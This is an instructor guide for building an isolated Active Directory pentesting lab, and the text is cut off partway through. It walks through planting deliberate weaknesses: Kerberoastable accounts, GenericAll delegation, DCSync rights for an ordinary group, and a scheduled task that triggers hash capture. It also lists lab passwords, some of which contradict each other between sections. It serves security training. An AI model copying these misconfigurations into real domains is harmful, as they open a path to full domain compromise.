---
id: LAB-04-GUIDE
title: LAB-04 Lab Guide
type: lab-guide
status: validated
version: "1.0.0"
owner: TCOD
audience:
- cadre
export: exclude
last_reviewed: 2026-09-23
tags: []
lab: LAB-04
modules:
- M12
reviewers:
  - technical-reviewer
  - instructional-reviewer
approved_by: TCOD
release_date: 2026-09-23
---
# Temps Commission Active Directory Pentesting Lab

> **Purpose:** Isolated Active Directory lab for authorized security testing, Windows domain enumeration, Kerberoasting, local administrator lateral movement, scheduled-task abuse, delegated group-control abuse, DCSync rights abuse, and final DCSync-based domain compromise validation.
>
> **Network isolation:** Run all VMs on a VirtualBox **Internal Network** with no Internet access. Do not reuse these credentials outside the lab.
>
> **Theme:** Temps Commission / Umbrella-style case archive environment.

---

## 1. Lab Overview

### Network

| Item                    | Value                           |
| ----------------------- | ------------------------------- |
| Hypervisor              | Oracle VirtualBox on Kali Linux |
| VirtualBox network type | Host-only Adapter               |
| Host-only interface     | `vboxnet4`                      |
| Network                 | `10.77.10.0/24`                 |
| Netmask                 | `255.255.255.0`                 |
| Default gateway         | None                            |
| DNS server              | `10.77.10.10`                   |
| DHCP                    | Disabled                        |
| Attacker machine        | Kali 2026.2 host machine        |

### Domain

| Item                    | Value                               |
| ----------------------- | ----------------------------------- |
| Active Directory domain | `temps-commission.local`            |
| NetBIOS domain name     | `TEMPS-COMMISSIO`                   |


> The NetBIOS name is intentionally shown as `TEMPS-COMMISSIO`. Windows truncates long NetBIOS names to 15 characters.

### Virtual Machines

| Hostname      | Operating system      | Role                                               |     IPv4 address |                                               DNS | Gateway         |
| ------------- | --------------------- | -------------------------------------------------- | ---------------: | ------------------------------------------------: | --------------- |
| `COM-DC01`    | Windows Server 2025   | Domain Controller, DNS, file server, case archive  | `10.77.10.10/24` |                                     `10.77.10.10` | None / isolated |
| `COM-TEMP01`  | Windows 11 Enterprise | Domain-joined administrative workstation           | `10.77.10.20/24` |                                     `10.77.10.10` | None / isolated |
| `COM-FIELD01` | Windows 11 Enterprise | Domain-joined field workstation / initial foothold | `10.77.10.30/24` |                                     `10.77.10.10` | None / isolated |


### Intended Attack Chain

```text
Kali only
↓
Responder captures dot NetNTLMv2 from COM-FIELD01
↓
Crack dot password
↓
Use dot for LDAP/domain enumeration
↓
Kerberoast svc_briefcase
↓
Crack svc_briefcase password
↓
WinRM to COM-FIELD01 and COM-TEMP01 as local admin
↓
COM-FIELD01 is mostly noise / dead end
↓
COM-TEMP01 contains BackupSync scheduled task
↓
C:\Scripts\backup.ps1 is writable by local Administrators
↓
BackupSync runs as svc_dispatch
↓
svc_dispatch has delegated Full Control / GenericAll over Infrastructure Operators
↓
Task adds dot to Infrastructure Operators
↓
Infrastructure Operators has DCSync replication rights on temps-commission.local
↓
dot performs DCSync and extracts domain credential material
↓
aj.carmichael Domain Admin NTLM hash is validated with pass-the-hash
↓
Final domain compromise is proven
```

> Earlier versions used `Infrastructure Operators → Commission Admins → Builtin Administrators` for final DC administrative access. That design was replaced because `Infrastructure Operators` became part of a protected administrative chain and SDProp/AdminSDHolder removed the custom `svc_dispatch` ACE overnight. The stable final design uses DCSync rights instead of DC local-administrator nesting.

---

## 2. Credential Inventory

### Domain Accounts

| Account                         | Display name / purpose                             | Password                           | Privileges / intended role                                                   | Password never expires |
| ------------------------------- | -------------------------------------------------- | ---------------------------------- | ---------------------------------------------------------------------------- | ---------------------- |
| `TEMPS-COMMISSIO\Administrator` | Built-in domain administrator                      | `ThisIsUncrackablePass2026!`       | Domain Admin                                                                 | Optional               |
| `TEMPS-COMMISSIO\dot`           | Junior case-management employee / initial foothold | `//BiteMeSideWays38` (rockyou.txt) | Regular domain user                                                          | Yes                    |
| `TEMPS-COMMISSIO\herb`          | Operations supervisor                              | `20YouShouldNotCrack26(`<br>       | Regular domain user / operations user                                        | Yes                    |
| `TEMPS-COMMISSIO\five`          | Field operative                                    | `20YouShouldNotCrack26(`           | Regular domain user                                                          | Yes                    |
| `TEMPS-COMMISSIO\lila.pitts`    | Senior field operative                             | `20YouShouldNotCrack26(`           | Regular domain user                                                          | Yes                    |
| `TEMPS-COMMISSIO\hazel`         | Field agent                                        | `20YouShouldNotCrack26(`           | Regular domain user                                                          | Yes                    |
| `TEMPS-COMMISSIO\cha.cha`       | Field agent                                        | `1!Compassion1!` (rockyou.txt)     | Regular domain user, password reuse blind lead.                              | Yes                    |
| `TEMPS-COMMISSIO\the.handler`   | Commission executive                               | Strong password recommended        | Privileged business user, not required for attack path                       | Yes                    |
| `TEMPS-COMMISSIO\aj.carmichael` | Board director / realistic existing administrator  | `UncrackablePassAgain2026!`        | Existing high-privilege admin for realism only; not required for attack path | Yes                    |
| `TEMPS-COMMISSIO\svc_briefcase` | Briefcase synchronization service                  | `!!HeadHunter&00)` (rockyou.txt)   | Kerberoastable service account; local admin on both workstations             | Yes                    |
| `TEMPS-COMMISSIO\svc_dispatch`  | Dispatch backup task identity                      | `20FuckYouPass26&`                 | Scheduled task identity; delegated control over Infrastructure Operators     | Yes                    |
| `TEMPS-COMMISSIO\svc_timeline`  | Timeline monitoring service                        | `20YouShouldNotCrack26(`           | Service account / noise                                                      | Yes                    |
| `TEMPS-COMMISSIO\svc_archive`   | Archive service                                    | `20YouShouldNotCrack26(`           | Service account / archive access                                             | Yes                    |
| `TEMPS-COMMISSIO\svc_reports`   | Reporting service                                  | TheyAreNeverGoingToCrackThis2026&  | Service account / reports access                                             | Yes                    |

> Only `dot` and `svc_briefcase` are intended to be cracked during normal student progression. `svc_dispatch` should not be Kerberoastable and should not be directly usable for WinRM/RDP/local login.

### Local Accounts

| Machine       | Account                                           | Password                        | Notes                                                                |
| ------------- | ------------------------------------------------- | ------------------------------- | -------------------------------------------------------------------- |
| `COM-DC01`    | Local `Administrator` during initial server setup | `ThisIsUncrackablePass2026!`    | Becomes domain Administrator after promotion                         |
| `COM-FIELD01` | No required extra local user                      | N/A                             | `dot` is a domain user who logs in to create the foothold profile    |
| `COM-TEMP01`  | Local `herb`                                      | `!1Compassion1!` (rockyou.txt)  | Intentional noise; same name as domain user but not the same account |
| `COM-TEMP01`  | Local `Administrator`                             | Optional / disabled recommended | May appear in SAM dump even when disabled                            |

### DSRM Credential

| Purpose | Password |
|---|---|
| Directory Services Restore Mode | `<set during DC promotion>` |

---

## 3. VirtualBox Network Configuration

1. Create or select an **Internal Network** in VirtualBox.
2. Attach `COM-DC01`, `COM-TEMP01`, `COM-FIELD01`, and Kali to the same Internal Network.
3. Do not attach NAT or bridged adapters unless explicitly needed for updates before final lab isolation.
4. Configure static IPv4 addresses according to the topology table.
5. Set the DNS server on all Windows machines to `10.77.10.10`.
6. Leave the default gateway blank for strict isolation, or use an isolated lab gateway if required.

Suggested internal network name:

```text
temps-commission-lab
```

Recommended Kali `/etc/hosts` entries:

```text
10.77.10.10    COM-DC01 COM-DC01.temps-commission.local temps-commission.local
10.77.10.20    COM-TEMP01 COM-TEMP01.temps-commission.local
10.77.10.30    COM-FIELD01 COM-FIELD01.temps-commission.local
```

---

# Part I — Domain Controller

## 4. Install and Prepare `COM-DC01`

### Initial Windows Server Setup

1. Install Windows Server 2025.
2. Set the local Administrator password.
3. Install VirtualBox Guest Additions.
4. Configure the network adapter:

```text
IPv4 address: 10.77.10.10
Subnet mask:  255.255.255.0
Default gateway: blank or isolated gateway
Preferred DNS: 10.77.10.10
```

5. Rename the computer:

```text
COM-DC01
```

6. Reboot if prompted.

---

## 5. Install Active Directory Domain Services and DNS

1. Open **Server Manager**.
2. Select **Add Roles and Features**.
3. Choose **Role-based or feature-based installation**.
4. Select the local server.
5. Install:
   - **Active Directory Domain Services**
   - **DNS Server**
6. Complete the installation.
7. In Server Manager, click the notification flag.
8. Select **Promote this server to a domain controller**.
9. Choose **Add a new forest**.
10. Set the root domain name:

```text
temps-commission.local
```

11. Set the DSRM password.
12. Accept the remaining defaults unless you need a specific lab setting.
13. Allow the server to reboot.
14. Log in as the domain Administrator.

The fully qualified account name is:

```text
TEMPS-COMMISSIO\Administrator
```

## 5A. Install and Configure AD CS for LDAPS Support

LDAPS on the domain controller requires the DC to have a valid server authentication certificate. The simplest lab-friendly method is to install **Active Directory Certificate Services** as an Enterprise Root CA on `COM-DC01` and then enroll a Domain Controller certificate.

> AD CS is included here so LDAP over SSL/TLS works correctly on port `636`. This is useful for tools such as Certipy, NetExec LDAP over LDAPS, ldapsearch with TLS, and general modern AD enumeration.

### Install Active Directory Certificate Services

On `COM-DC01`, open:

```text
Server Manager
> Manage
> Add Roles and Features
```

Use the wizard:

```text
Installation type: Role-based or feature-based installation
Server selection: COM-DC01
Server roles: Active Directory Certificate Services
```

When prompted, install the required management tools.

On the **Role Services** page, select:

```text
Certification Authority
Certification Authority Web Enrollment: optional, not required for LDAPS
```

For this lab, only **Certification Authority** is required.

Finish the installation.

---

### Configure the Certification Authority

After installation, click the notification flag in Server Manager and select:

```text
Configure Active Directory Certificate Services on the destination server
```

Use the following settings:

```text
Credentials: TEMPS-COMMISSIO\Administrator
Role Services: Certification Authority
Setup Type: Enterprise CA
CA Type: Root CA
Private Key: Create a new private key
Cryptography: RSA#Microsoft Software Key Storage Provider
Key length: 2048 or 4096
Hash algorithm: SHA256
CA name: temps-COM-DC01-CA
Validity period: 10 years or lab preference
Certificate database location: default
Certificate log location: default
```

Complete the configuration.

Recommended CA name:

```text
temps-COM-DC01-CA
```

Reboot `COM-DC01` after configuration.

---

### Verify Certificate Templates Are Available

After reboot, open:

```text
Server Manager
> Tools
> Certification Authority
```

Expand:

```text
temps-COM-DC01-CA
```

Check:

```text
Certificate Templates
```

You should see templates such as:

```text
Domain Controller
Domain Controller Authentication
Kerberos Authentication
Computer
```

For LDAPS, a certificate based on **Domain Controller Authentication** or **Kerberos Authentication** is appropriate because it contains Server Authentication capability.

---
### Refresh Certificate Enrollment Policy on the Domain Controller

Before manually requesting the certificate, refresh Group Policy and certificate enrollment policy on `COM-DC01`.

Open **Command Prompt or PowerShell as Administrator** and run:

```
gpupdate /force
```

Then run:

```
certutil -pulse
```

This forces certificate auto-enrollment processing.

You can also check whether the DC automatically enrolled a certificate already:

```
certutil -store my
```

Look for a certificate issued by:

```
temps-COM-DC01-CA
```

with a subject or DNS name related to:

```
COM-DC01.temps-commission.local
```

If the certificate already exists in the local machine personal store, manual enrollment may not be necessary.

---
### Enroll a Domain Controller Certificate Manually

On `COM-DC01`, open Microsoft Management Console:

```text
Win + R
mmc
```

Then:

```text
File
> Add/Remove Snap-in
> Certificates
> Add
> Computer account
> Local computer
> Finish
> OK
```

Go to:

```text
Certificates (Local Computer)
> Personal
> Certificates
```

Right-click:

```text
Certificates
> All Tasks
> Request New Certificate
```

Use the wizard:

```text
Certificate Enrollment
> Next
> Active Directory Enrollment Policy
> Next
```

Select one of these templates:

```text
Domain Controller Authentication
```

or:

```text
Kerberos Authentication
```

Click:

```text
Enroll
Finish
```

You should now see a certificate in:

```text
Certificates (Local Computer)
> Personal
> Certificates
```

The certificate should be issued to:

```text
COM-DC01.temps-commission.local
```

or the domain controller identity.

Double-click the certificate and verify:

```text
Certification Path: valid
Enhanced Key Usage: Server Authentication
```

---

### Confirm the Certificate Is Trusted

In the same MMC console, check that the CA certificate exists under:

```text
Certificates (Local Computer)
> Trusted Root Certification Authorities
> Certificates
```

Expected issuer:

```text
temps-COM-DC01-CA
```

Because this is an Enterprise Root CA, domain-joined machines should automatically trust it after Group Policy refresh.

To force refresh:

```cmd
gpupdate /force
```

---

### Restart AD DS or Reboot the DC

LDAPS usually becomes available automatically once the domain controller has a suitable certificate. For lab reliability, reboot the DC:

```cmd
shutdown /r /t 0
```

Alternatively, restart AD DS-related services, but rebooting is simpler and cleaner in this lab.

---

### Validate LDAPS Locally on the DC

After reboot, check that port `636` is listening:

```powershell
netstat -ano | findstr ":636"
```

Expected:

```text
TCP    0.0.0.0:636    ...    LISTENING
TCP    [::]:636       ...    LISTENING
```

You can also test with PowerShell:

```powershell
Test-NetConnection COM-DC01.temps-commission.local -Port 636
```

Expected:

```text
TcpTestSucceeded : True
```

---

### Validate LDAPS from Kali

Add or confirm `/etc/hosts` on Kali:

```text
10.77.10.10    COM-DC01 COM-DC01.temps-commission.local temps-commission.local
```

Test the LDAPS port:

```bash
nmap -Pn -p 389,636 COM-DC01.temps-commission.local
```

Expected:

```text
389/tcp open  ldap
636/tcp open  ldapssl
```

Test LDAP over SSL with NetExec:

```bash
nxc ldap COM-DC01.temps-commission.local \
  -d TEMPS-COMMISSIO \
  -u dot \
  -p 'sunshine' \
  --port 636
```

Or, if your NetExec version supports the LDAPS switch:

```bash
nxc ldap COM-DC01.temps-commission.local \
  -d TEMPS-COMMISSIO \
  -u dot \
  -p 'sunshine' \
  --use-ldaps
```

Expected:

```text
Valid credentials
LDAP/LDAPS bind succeeds
```

---

### Optional: Export the Root CA Certificate for Kali Trust

Some tools can connect to LDAPS without trusting the CA if certificate validation is relaxed, but for cleaner testing you can export the CA certificate.

On `COM-DC01`, open:

```text
certlm.msc
```

Go to:

```text
Trusted Root Certification Authorities
> Certificates
> temps-COM-DC01-CA
```

Right-click:

```text
All Tasks
> Export
```

Export as:

```text
Base-64 encoded X.509 (.CER)
```

Save as:

```text
C:\Temp\temps-COM-DC01-CA.cer
```

Copy it to Kali and install it:

```bash
sudo cp temps-COM-DC01-CA.cer /usr/local/share/ca-certificates/temps-COM-DC01-CA.crt
sudo update-ca-certificates
```

Then retest LDAPS.

---

## 6. Configure DNS

### Verify the Forward Lookup Zone

1. Open **Server Manager → Tools → DNS**.
2. Expand the server.
3. Confirm that the `temps-commission.local` forward lookup zone exists.

### Create A Records

Create the following A records in:

```text
Forward Lookup Zones > temps-commission.local
```

| Host record | IP address | Purpose |
|---|---:|---|
| `archive` | `10.77.10.10` | Case archive alias |
| `hq` | `10.77.10.10` | Headquarters alias |
| `dispatch` | `10.77.10.10` | Dispatch alias |
| `timeline` | `10.77.10.10` | Timeline alias |
| `briefcase` | `10.77.10.10` | Briefcase service alias |

Optional CNAME:

| Record | Target |
|---|---|
| `files` | `COM-DC01.temps-commission.local` |

Expected useful paths:

```text
\\archive.temps-commission.local\CaseArchive
\\files.temps-commission.local\CaseArchive
\\COM-DC01\CaseArchive
```

> Do **not** create a DNS record for `briefcase-sync`. That missing name is used to trigger LLMNR/NBT-NS/WebDAV behavior for the initial capture.

### Optional Reverse Lookup Zone

Create a reverse lookup zone for:

```text
10.77.10.0/24
```

Network ID:

```text
10.77.10
```

---

# Part II — Active Directory Structure

## 7. Create Organizational Units

Open:

```text
Server Manager → Tools → Active Directory Users and Computers
```

Create this OU structure:

```text
temps-commission.local
└── Temps Commission
    ├── Workstations
    │   ├── Admin Workstations
    │   └── Field Workstations
    ├── Servers
    ├── Users
    │   ├── Board
    │   ├── Executives
    │   ├── Operations
    │   ├── Field Operatives
    │   ├── Case Management
    │   └── Service Accounts
    ├── Groups
    │   ├── Security Groups
    │   └── Delegated Groups
    └── Case Archive
```

Place computer objects as follows after domain join:

| Computer | OU |
|---|---|
| `COM-DC01` | Domain Controllers default OU, or `Temps Commission > Servers` only if intentionally moved with care |
| `COM-TEMP01` | `Temps Commission > Workstations > Admin Workstations` |
| `COM-FIELD01` | `Temps Commission > Workstations > Field Workstations` |

---

## 8. Create Domain Groups

### Security Groups

Create these groups in:

```text
Temps Commission > Groups > Security Groups
```

| Group | Purpose |
|---|---|
| `Commission Board` | Board-level users |
| `Commission Executives` | Executive users |
| `Commission Admins` | Realistic privileged admin group; not used in final DCSync path |
| `Commission Operations` | Operations users |
| `Commission Case Management` | Case-management users |
| `Commission Field Users` | Field users |
| `Senior Field Operatives` | Senior field users |
| `Case Archive Readers` | Read access to case archive |
| `Case Archive Editors` | Modify access to case archive |
| `Briefcase Users` | Briefcase service/users |
| `Timeline Monitoring Users` | Timeline users/service |
| `Dispatch Users` | Dispatch users/service |
| `Report Writers` | Reporting users/service |
| `Remote Management Users` | Optional remote management group / noise |

### Delegated Groups

Create these groups in:

```text
Temps Commission > Groups > Delegated Groups
```

| Group | Purpose |
|---|---|
| `Infrastructure Operators` | Group that `svc_dispatch` can modify; receives DCSync rights; starts empty |
| `Workstation Join Operators` | Optional delegated group / realism |
| `Password Reset Operators` | Optional delegated group / realism |

### Final DCSync Privilege Model

For the final working design, **do not** nest `Infrastructure Operators` into `Commission Admins`, `Domain Admins`, `Builtin\Administrators`, or any other protected administrative group.

The stable final privilege model is:

```text
svc_dispatch
↓ Full Control / GenericAll over
Infrastructure Operators
↓ DCSync rights over
temps-commission.local domain root
```

`Commission Admins` may still exist for realism and for the high-value user `aj.carmichael`, but it is not part of the intended student attack path.

The purpose of this change is stability:

```text
Infrastructure Operators remains unprotected
svc_dispatch ACE remains in place
BloodHound can show the GenericAll edge
DCSync works without making dot a local admin on COM-DC01
```

---

## 9. Create Domain Users and Service Accounts

Create users in the relevant OUs:

### Case Management

| Username | Group memberships                                                      | Notes                                                                               |
| -------- | ---------------------------------------------------------------------- | ----------------------------------------------------------------------------------- |
| `dot`    | `Commission Case Management`, `Case Archive Readers`, `Report Writers` | Initial foothold; password `//BiteMeSideWays38`; not local admin; not WinRM-capable |

### Operations / Executives / Board

| Username | Suggested groups | Notes |
|---|---|---|
| `herb` | `Commission Operations`, `Case Archive Editors`, `Dispatch Users`, `Timeline Monitoring Users` | Domain user, distinct from local `COM-TEMP01\herb` |
| `the.handler` | `Commission Executives`, `Commission Admins`, `Case Archive Editors` | Executive user |
| `aj.carmichael` | `Commission Board`, `Commission Admins` | Existing Domain Admin / high-value user; used after DCSync to validate pass-the-hash |

### Field Operatives

| Username | Suggested groups |
|---|---|
| `five` | `Commission Field Users`, `Briefcase Users`, `Case Archive Readers` |
| `lila.pitts` | `Commission Field Users`, `Senior Field Operatives`, `Briefcase Users`, `Case Archive Editors` |
| `hazel` | `Commission Field Users`, `Briefcase Users`, `Case Archive Readers` |
| `cha.cha` | `Commission Field Users`, `Briefcase Users`, `Case Archive Readers` |

### Service Accounts

Create in:

```text
Temps Commission > Users > Service Accounts
```

| Account         | Password                | Groups                      | Important configuration                                                          |
| --------------- | ----------------------- | --------------------------- | -------------------------------------------------------------------------------- |
| `svc_briefcase` | `Password1`             | `Briefcase Users`           | Kerberoastable; local admin on both workstations; password never expires         |
| `svc_dispatch`  | Strong service password | `Dispatch Users`            | No SPN; scheduled task identity; delegated control over Infrastructure Operators |
| `svc_timeline`  | Strong service password | `Timeline Monitoring Users` | Noise / realism                                                                  |
| `svc_archive`   | Strong service password | `Case Archive Editors`      | Noise / archive service                                                          |
| `svc_reports`   | Strong service password | `Report Writers`            | Kerberoastable - uncrackable; Noise / reporting service                          |

Set service accounts:

```text
User cannot change password: checked
Password never expires: checked
User must change password at next logon: unchecked
Account is disabled: unchecked
```

---

## 10. Configure `svc_briefcase` SPN for Kerberoasting

On `COM-DC01`, open ADUC:

```text
View > Advanced Features
```

Open:

```text
svc_briefcase > Properties > Attribute Editor > servicePrincipalName
```

Add:

```text
HTTP/briefcase
HTTP/briefcase.temps-commission.local
```

Do **not** set an SPN on `svc_dispatch`.

Expected Kerberoast behavior:

```text
svc_briefcase appears in Kerberoast output
svc_dispatch does not appear in Kerberoast output
```

Repeat the same steps for `svc_reports` - set uncrackable password - noise for kerberoasting.

---

## 11. Configure Delegation for `svc_dispatch` and DCSync Rights

This is the core AD misconfiguration for the final lab design.

There are two separate permissions:

```text
1. svc_dispatch can modify Infrastructure Operators.
2. Infrastructure Operators can perform DCSync against the domain root.
```

Do **not** make `Infrastructure Operators` a member of `Commission Admins`, `Domain Admins`, `Builtin\Administrators`, or any other protected administrative group. That older design works briefly, but SDProp/AdminSDHolder can remove the custom ACE later.

### 11.1 Remove Old Privileged Nesting

On `COM-DC01`, open:

```text
Server Manager > Tools > Active Directory Users and Computers
```

Enable:

```text
View > Advanced Features
```

Go to:

```text
Temps Commission > Groups > Delegated Groups > Infrastructure Operators
```

Open:

```text
Infrastructure Operators > Properties > Member Of
```

Remove memberships such as:

```text
Commission Admins
Remote Management Users
Domain Admins
Administrators
Account Operators
Server Operators
Backup Operators
```

Final intended state:

```text
Infrastructure Operators Member Of: empty or only harmless non-privileged groups
```

### 11.2 Confirm `Infrastructure Operators` Is Not Protected

Open:

```text
Infrastructure Operators > Properties > Attribute Editor
```

Find:

```text
adminCount
```

Expected:

```text
<not set>
```

If it is set to `1`, clear it:

```text
adminCount > Edit > Clear > OK > Apply
```

Then verify again after some time or after a reboot. It should stay empty because the group is no longer nested into the protected admin chain.

### 11.3 Give `svc_dispatch` Full Control over `Infrastructure Operators`

Open:

```text
Infrastructure Operators > Properties > Security > Advanced
```

Remove old/broken `svc_dispatch` permission entries if present.

Add a clean entry:

```text
Add > Select a principal
```

Principal:

```text
TEMPS-COMMISSIO\svc_dispatch
```

Set:

```text
Type: Allow
Applies to: This object only
Permission: Full control
Inherited from: None
```

Click:

```text
OK > Apply > OK
```

This is the GUI equivalent of `GenericAll` over the group object.

Expected BloodHound edge:

```text
svc_dispatch -- GenericAll --> Infrastructure Operators
```

### 11.4 Give `Infrastructure Operators` DCSync Rights on the Domain Root

In ADUC, go to the top domain object:

```text
temps-commission.local
```

Right-click:

```text
temps-commission.local > Properties
```

Open:

```text
Security > Advanced
```

Click:

```text
Add > Select a principal
```

Enter:

```text
TEMPS-COMMISSIO\Infrastructure Operators
```

Click:

```text
Check Names > OK
```

Set:

```text
Type: Allow
Applies to: This object only
```

In the permissions list, enable these extended rights:

```text
Replicating Directory Changes
Replicating Directory Changes All
Replicating Directory Changes In Filtered Set
```

Click:

```text
OK > Apply > OK
```

Expected final rights:

```text
Infrastructure Operators -- GetChanges --> temps-commission.local
Infrastructure Operators -- GetChangesAll --> temps-commission.local
Infrastructure Operators -- GetChangesInFilteredSet --> temps-commission.local
```

### 11.5 Why DCSync Replaced the Previous Admin-Group Chain

The old design was:

```text
Infrastructure Operators
↓ MemberOf
Commission Admins
↓ MemberOf
Builtin Administrators on COM-DC01
```

That caused `Infrastructure Operators` to become indirectly protected by AdminSDHolder/SDProp. The lab symptom was:

```text
svc_dispatch permission worked immediately
DC stayed on overnight
SDProp reset the protected object's security descriptor
svc_dispatch ACE disappeared
BloodHound no longer showed outbound object control
```

The DCSync design avoids that:

```text
Infrastructure Operators is not a protected admin group
svc_dispatch delegation remains stable
final compromise is proven by DCSync and pass-the-hash validation
```

# Part III — File Share and Case Archive

## 12. Create `CaseArchive` Share

On `COM-DC01`, create:

```text
C:\CaseArchive
```

Suggested subfolders:

```text
C:\CaseArchive\Active Cases
C:\CaseArchive\Closed Cases
C:\CaseArchive\Field Reports
C:\CaseArchive\Briefcase Logs
C:\CaseArchive\Timeline Anomalies
C:\CaseArchive\Dispatch Orders
C:\CaseArchive\Board Review
```

Create SMB share:

```text
Share name: CaseArchive
Path: C:\CaseArchive
UNC: \\COM-DC01\CaseArchive
```

Suggested permissions:

| Principal | Access |
|---|---|
| `Domain Admins` | Full Control |
| `Commission Admins` | Full Control |
| `Case Archive Editors` | Modify |
| `Case Archive Readers` | Read & Execute |
| `svc_archive` | Modify |
| `svc_reports` | Read or Modify as needed |

Keep sensitive sections such as `Board Review` restricted to board/executive/admin users if desired.

---

# Part IV — Group Policy and Security Settings

## 13. Domain Baseline GPO

Create and link to domain root:

```text
TC-Domain-Baseline
```

Suggested settings:

```text
Minimum password length: 8+
Password complexity: Enabled
Maximum password age: 90 days, or disabled for lab convenience
Account lockout threshold: 0 or lab-specific value
```

---

## 14. Workstation Baseline GPO

Create and link to:

```text
Temps Commission > Workstations
```

Name:

```text
TC-Workstation-Baseline
```

Recommended purpose:

```text
Basic workstation controls, SMB/WinRM firewall rules, and stable lab behavior.
```

---

## 15. Workstation Firewall and Sharing

On both workstations, enable File and Printer Sharing for the Domain profile.

GUI path:

```text
Control Panel
> System and Security
> Windows Defender Firewall
> Allow an app or feature through Windows Defender Firewall
```

Enable:

```text
File and Printer Sharing: Domain
```

Also ensure:

```text
Network profile: Domain network
Server service: Running / Automatic
Workstation service: Running / Automatic
```

This supports NetExec SMB validation.

---

## 16. WinRM on Workstations

Enable WinRM on both:

```text
COM-FIELD01
COM-TEMP01
```

Do **not** enable or rely on WinRM for the DC as part of the intended student path.

GUI steps on each workstation:

1. Open `services.msc`.
2. Find **Windows Remote Management (WS-Management)**.
3. Set:

```text
Startup type: Automatic
Status: Running
```

4. Open:

```text
Windows Defender Firewall with Advanced Security > Inbound Rules
```

5. Enable the Domain-profile rule:

```text
Windows Remote Management (HTTP-In)
```

`svc_briefcase` does **not** need to be added to local `Remote Management Users` because it is already local Administrator on both workstations.

Expected behavior:

```text
dot: WinRM denied
svc_briefcase: WinRM works on COM-FIELD01 and COM-TEMP01
svc_briefcase: No WinRM/admin access on COM-DC01
```

---

# Part V — Workstations

## 17. Install and Prepare `COM-FIELD01`

1. Install Windows 11 Enterprise.
2. Install VirtualBox Guest Additions.
3. Rename the computer:

```text
COM-FIELD01
```

4. Configure static networking:

```text
IPv4 address: 10.77.10.30
Subnet mask:  255.255.255.0
Default gateway: blank or isolated gateway
Preferred DNS: 10.77.10.10
```

5. Join the domain:

```text
temps-commission.local
```

6. Move the computer object into:

```text
Temps Commission > Workstations > Field Workstations
```

7. Log in once as:

```text
TEMPS-COMMISSIO\dot
```

This creates the initial foothold user profile.

---

## 18. Configure Initial Capture Trigger on `COM-FIELD01`

Log in as an admin, for example:

```
TEMPS-COMMISSIO\Administrator
```

or another local admin on `COM-FIELD01`.

---

### Create script folder

On `COM-FIELD01`, create:

```
C:\ProgramData\BriefcaseSync
```

---

### Create the batch file

Inside:

```
C:\ProgramData\BriefcaseSync
```

create:

```
briefcase-check.bat
```

Content:

```
@echo off
timeout /t 45 /nobreak >nul
dir \\briefcase-sync\dropbox >nul 2>&1
exit /b
```

Use a delay like `45` seconds so the network stack, DNS client, and domain services have time to initialize after boot.

---

### Open Task Scheduler

Open:

```
Start > Task Scheduler
```

Then click:

```
Task Scheduler Library
```

Right-click and select:

```
Create Task
```

Do **not** use “Create Basic Task”. Use **Create Task**.

---

### General tab

Set:

```
Name: Briefcase Sync Check
Description: Checks Briefcase synchronization path at startup.
```

Set security options:

```
Run whether user is logged on or not
```

Check:

```
Run with highest privileges
```

Set:

```
Configure for: Windows 10 / Windows Server 2019 or later
```

Now click:

```
Change User or Group
```

Enter:

```
TEMPS-COMMISSIO\dot
```

Click **Check Names**, then **OK**.

Important: when you save the task, Windows will ask for `dot`’s password.

---

### Triggers tab

Go to **Triggers**.

Click:

```
New
```

Set:

```
Begin the task: At startup
Delay task for: 1 minute
Repeat task every: 2 minutes
For a duration of Indefinitely
```


Enable:

```
Enabled
```

Click **OK**.

---

### Actions tab

Go to **Actions**.

Click:

```
New
```

Set:

```
Action: Start a program
```

Program/script:

```
C:\ProgramData\BriefcaseSync\briefcase-check.bat
```

Start in:

```
C:\ProgramData\BriefcaseSync
```

Click **OK**.

---

### Conditions tab

Go to **Conditions**.

Uncheck:

```
Start the task only if the computer is on AC power
```

Optional:

```
Start only if the following network connection is available
```

I usually leave this unchecked for labs, because the `timeout` in the script already handles delay.

---

### Settings tab

Go to **Settings**.

Enable:

```
Allow task to be run on demand
Run task as soon as possible after a scheduled start is missed
If the task fails, restart every: 1 minute
Attempt restart up to: 3 times
```

Set:

```
Stop the task if it runs longer than: 5 minutes
```

Click **OK**.

When prompted, enter `dot`’s password.

This causes Windows to try to resolve a nonexistent internal host, supporting LLMNR/NBT-NS/WebDAV capture in the lab.

---

## 19. Install and Prepare `COM-TEMP01`

1. Install Windows 11 Enterprise.
2. Install VirtualBox Guest Additions.
3. Rename the computer:

```text
COM-TEMP01
```

4. Configure static networking:

```text
IPv4 address: 10.77.10.20
Subnet mask:  255.255.255.0
Default gateway: blank or isolated gateway
Preferred DNS: 10.77.10.10
```

5. Join the domain:

```text
temps-commission.local
```

6. Move the computer object into:

```text
Temps Commission > Workstations > Admin Workstations
```

7. Optionally create local account:

```text
COM-TEMP01\herb
```

Make `COM-TEMP01\herb` a local Administrator as intentional noise.

> This local `herb` account is not the same as `TEMPS-COMMISSIO\herb`. The naming overlap is intentional to teach account context and details.

---

## 20. Add `svc_briefcase` as Local Administrator

On both workstations:

```text
COM-FIELD01
COM-TEMP01
```

Open:

```text
Computer Management
> Local Users and Groups
> Groups
> Administrators
```

Add:

```text
TEMPS-COMMISSIO\svc_briefcase
```

Expected local admin state:

| Machine | Expected key local admin entries |
|---|---|
| `COM-FIELD01` | `TEMPS-COMMISSIO\Domain Admins`, `TEMPS-COMMISSIO\svc_briefcase` |
| `COM-TEMP01` | `TEMPS-COMMISSIO\Domain Admins`, `TEMPS-COMMISSIO\svc_briefcase`, optional `COM-TEMP01\herb` |

`svc_briefcase` should **not** be local admin on `COM-DC01`.

---

# Part VI — Scheduled Task Escalation

## 21. Prepare `svc_dispatch` User Rights on `COM-TEMP01`

The scheduled task runs as:

```text
TEMPS-COMMISSIO\svc_dispatch
```

On `COM-TEMP01`, open:

```text
secpol.msc
```

Go to:

```text
Local Policies > User Rights Assignment
```

Allow:

```text
Log on as a batch job: TEMPS-COMMISSIO\svc_dispatch
```

Deny direct use:

```text
Deny log on locally: TEMPS-COMMISSIO\svc_dispatch
Deny log on through Remote Desktop Services: TEMPS-COMMISSIO\svc_dispatch
```

Do **not** add `svc_dispatch` to:

```text
Deny log on as a batch job
```

Error `2147943785 / 0x80070569` in Task Scheduler means the account lacks the required batch logon right.

---

## 22. Create `C:\Scripts\backup.ps1`

On `COM-TEMP01`, create:

```text
C:\Scripts
C:\Scripts\backup.ps1
```

Clean baseline script:

```powershell
$LogPath = "C:\Scripts\backup.log"
$Time = Get-Date -Format "yyyy-MM-dd HH:mm:ss"

Add-Content -Path $LogPath -Value "$Time BackupSync started."

